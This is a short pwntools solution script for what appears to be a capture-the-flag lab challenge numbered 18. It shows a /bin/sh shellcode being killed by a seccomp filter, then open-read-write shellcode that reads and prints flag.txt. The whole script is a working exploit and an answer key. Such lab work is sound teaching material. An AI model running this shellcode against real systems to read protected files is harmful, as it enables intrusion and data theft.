"""18 seccomp + ORW: execve is killed by the filter, so the shellcode opens flag.txt, reads it and writes it
to stdout (open-read-write)."""
from common import start, step, show, done, find_flag
from pwn import asm, shellcraft

step("Try a normal /bin/sh shellcode first: the process dies from SIGSYS (seccomp kill)")
_, io = start("18")
io.sendafter(b"bytes): ", asm(shellcraft.sh()))
io.wait()
show("exit code", f"{io.poll()} (negative = killed by signal; -31 is SIGSYS)")
step("ORW shellcode: open('flag.txt') -> read(fd, rsp, 100) -> write(1, rsp, 100)")
sc = shellcraft.open("flag.txt") + shellcraft.read("rax", "rsp", 100) + shellcraft.write(1, "rsp", 100) + shellcraft.exit(0)
_, io = start("18")
io.sendafter(b"bytes): ", asm(sc))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
